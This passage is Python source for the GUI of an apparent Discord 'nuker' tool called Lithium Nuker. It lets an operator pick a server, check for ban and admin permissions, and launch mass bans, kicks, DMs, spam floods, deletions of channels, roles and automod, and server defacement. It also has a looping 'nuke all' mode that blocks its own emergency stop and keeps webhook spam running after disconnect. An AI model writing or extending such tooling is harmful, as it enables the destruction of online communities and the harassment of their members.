        self.log(f"Auth failed: {msg}", "error")

    def _on_guild_selected(self, event=None):
        if self.bot:
            sel = self.guild_var.get()
            for g in self.bot.guilds:
                if f"{g.name} | {g.member_count} members | ID: {g.id}" == sel:
                    self._set_target_guild(g)
                    break

    def _set_target_guild(self, guild):
        self.selected_guild = guild
        self.state.target_guild = guild
        self.log(f"Target: {guild.name} | {guild.member_count} members", "info")
        perms = guild.me.guild_permissions
        if perms.administrator:
            self.log("Permissions: ADMINISTRATOR ✓", "success")
        else:
            missing = []
            if not perms.ban_members: missing.append("Ban Members")
            if not perms.kick_members: missing.append("Kick Members")
            if not perms.manage_channels: missing.append("Manage Channels")
            if not perms.manage_roles: missing.append("Manage Roles")
            if not perms.manage_webhooks: missing.append("Manage Webhooks")
            if not perms.manage_nicknames: missing.append("Manage Nicknames")
            if not perms.manage_guild: missing.append("Manage Server")
            self.log(f"WARNING: Missing perms: {', '.join(missing)}", "warning")
        self._enable_commands()

    def _enable_commands(self):
        for bid, btn in self.cmd_buttons.items():
            if bid == "nuke_all":
                btn.config(state=tk.NORMAL, bg="#8B0000", fg=TEXT_WHITE)
                self._bind_hover(btn, "#8B0000", "#cc0000", "#660000")
            else:
                btn.config(state=tk.NORMAL, bg=PURPLE, fg=TEXT_WHITE)
                self._bind_hover(btn, PURPLE, HOVER_PURPLE, PRESS_PURPLE)
        if not self.state.nuke_all_active:
            self.stop_btn.config(state=tk.NORMAL)

    def _disable_commands(self):
        for bid, btn in self.cmd_buttons.items():
            btn.config(state=tk.DISABLED, bg=BUTTON_DISABLED_BG, fg=TEXT_GRAY)
        self.stop_btn.config(state=tk.DISABLED)

    def _run_cmd(self, coro, name):
        if not self.state.is_authenticated or not self.selected_guild:
            return
        async def wrapper():
            try:
                await coro(self.selected_guild)
            except Exception as e:
                self.log(f"[{name}] Error: {e}", "error")
        self.bridge.schedule(wrapper())

    def _on_mass_dm(self):
        self.log("[Mass DM] Initiated", "info")
        self._run_cmd(lambda g: self.executor.mass_dm(g, DEFAULT_DM_MESSAGE), "mass_dm")
    def _on_mass_kick(self):
        self._run_cmd(self.executor.mass_kick, "mass_kick")
    def _on_mass_ban(self):
        self._run_cmd(self.executor.mass_ban, "mass_ban")
    def _on_spam_channels(self):
        self._run_cmd(self.executor.spam_channels, "spam_channels")
    def _on_spam_voice(self):
        self._run_cmd(self.executor.spam_voice_channels, "spam_voice")
    def _on_spam_threads(self):
        self._run_cmd(self.executor.spam_threads, "spam_threads")
    def _on_spam_roles(self):
        self._run_cmd(self.executor.spam_roles, "spam_roles")
    def _on_delete_channels(self):
        self._run_cmd(self.executor.delete_channels, "delete_channels")
    def _on_delete_roles(self):
        self._run_cmd(self.executor.delete_roles, "delete_roles")
    def _on_spam_embeds(self):
        self._run_cmd(self.executor.spam_embeds, "spam_embeds")
    def _on_spam_webhooks(self):
        self._run_cmd(self.executor.spam_webhooks, "spam_webhooks")
    def _on_mass_nickname(self):
        self._run_cmd(self.executor.mass_nickname, "mass_nickname")
    def _on_rename_channels(self):
        self._run_cmd(self.executor.rename_channels, "rename_channels")
    def _on_delete_emojis(self):
        self._run_cmd(self.executor.delete_emojis, "delete_emojis")
    def _on_delete_stickers(self):
        self._run_cmd(self.executor.delete_stickers, "delete_stickers")
    def _on_deface_server(self):
        self._run_cmd(self.executor.deface_server, "deface_server")
    def _on_invite_flood(self):
        self._run_cmd(self.executor.invite_flood, "invite_flood")
    def _on_mass_pin_spam(self):
        self._run_cmd(self.executor.mass_pin_spam, "mass_pin_spam")
    def _on_mass_unpin(self):
        self._run_cmd(self.executor.mass_unpin, "mass_unpin")
    def _on_permission_spam(self):
        self._run_cmd(self.executor.permission_spam, "permission_spam")
    def _on_delete_events(self):
        self._run_cmd(self.executor.delete_events, "delete_events")
    def _on_delete_automod(self):
        self._run_cmd(self.executor.delete_automod, "delete_automod")
    def _on_mass_purge(self):
        self._run_cmd(self.executor.mass_purge, "mass_purge")
    def _on_mass_role_assign(self):
        self._run_cmd(self.executor.mass_role_assign, "mass_role_assign")
    def _on_mass_role_remove(self):
        self._run_cmd(self.executor.mass_role_remove, "mass_role_remove")
    def _on_mass_voice_deafen(self):
        self._run_cmd(self.executor.mass_voice_deafen, "mass_voice_deafen")
    def _on_mass_timeout(self):
        self._run_cmd(self.executor.mass_timeout, "mass_timeout")
    def _on_spam_forums(self):
        self._run_cmd(self.executor.spam_forums, "spam_forums")
    def _on_spam_stage(self):
        self._run_cmd(self.executor.spam_stage, "spam_stage")
    def _on_mass_react_spam(self):
        self._run_cmd(self.executor.mass_react_spam, "mass_react_spam")
    def _on_mass_edit_spam(self):
        self._run_cmd(self.executor.mass_edit_spam, "mass_edit_spam")
    def _on_mass_mention_spam(self):
        self._run_cmd(self.executor.mass_mention_spam, "mass_mention_spam")
    def _on_corrupt_widget(self):
        self._run_cmd(self.executor.corrupt_widget, "corrupt_widget")
    def _on_mass_dm_custom(self):
        custom_msg = simpledialog.askstring("Custom DM Message", "Enter the custom message to DM all members:")
        if custom_msg:
            self.log(f"[Mass DM Custom] Initiated", "info")
            self._run_cmd(lambda g: self.executor.mass_dm_custom(g, custom_msg), "mass_dm_custom")

    def _on_nuke_all(self):
        if not messagebox.askyesno(
            "☢️ NUKE ALL CONFIRMATION",
            "☢️ WARNING: NUKE ALL CANNOT BE STOPPED ONCE STARTED ☢️\n\n"
            "This will COMPLETELY ANNIHILATE the selected server 24/7.\n\n"
            "ALL channels, roles, emojis, stickers will be deleted.\n"
            "ALL members will be kicked/banned/timed out.\n"
            "The server will be renamed and defaced.\n"
            "AutoMod, events, pins, permissions, widgets will be corrupted.\n"
            "Messages will be purged and spam will flood every vector.\n"
            "This runs IN A LOOP and will continue until manually killed.\n"
            "Webhook spam is PERSISTENT and survives bot disconnects.\n\n"
            "This action is IRREVERSIBLE AND UNSTOPPABLE.\n\n"
            "Are you ABSOLUTELY SURE you want to proceed?",
            icon="warning"
        ):
            return
        self.log("☢️ [NUKE ALL] User confirmed UNSTOPPABLE full annihilation.", "nuke")
        self.log("☢️ [NUKE ALL] EMERGENCY STOP IS NOW DISABLED.", "nuke")
        self.log("☢️ [NUKE ALL] Persistent webhook spam activated.", "nuke")
        self.state.nuke_all_active = True
        self.stop_btn.config(state=tk.DISABLED, bg="#330000")
        for bid, btn in self.cmd_buttons.items():
            if bid != "nuke_all":
                btn.config(state=tk.DISABLED, bg="#1a1a1a", fg="#555555")
        self._run_cmd(self.executor.nuke_all, "nuke_all")

    def _on_emergency_stop(self):
        if self.state.nuke_all_active:
            self.log("☢️ [NUKE ALL] EMERGENCY STOP BLOCKED. NUKE ALL IS UNSTOPPABLE.", "error")
            self.log("☢️ [NUKE ALL] The annihilation continues. There is no escape.", "error")
            self.log("☢️ [NUKE ALL] Persistent webhook spam continues independently.", "error")
            return
        if self.state.stop_event:
            self.state.stop_event.set()
            self.log("🛑 EMERGENCY STOP ENGAGED — All operations halted.", "warning")
            self.state.stop_event = asyncio.Event()

    def _on_close(self):
        if self.state.stop_event:
            self.state.stop_event.set()
        if self.glitch_effect:
            self.glitch_effect.stop()
        if self.bot and self.state.is_authenticated:
            try:
                self.bridge.run_sync(self.bot.close(), timeout=5)
            except Exception:
                pass
        self.bridge.shutdown()
        self.destroy()

if __name__ == "__main__":
    print("Starting Lithium Nuker  — ...")
    print("34 NUKE VECTORS UNLOCKED")
    print("Persistent webhook spam module loaded.")
    app = LithiumNuker()
    app.mainloop()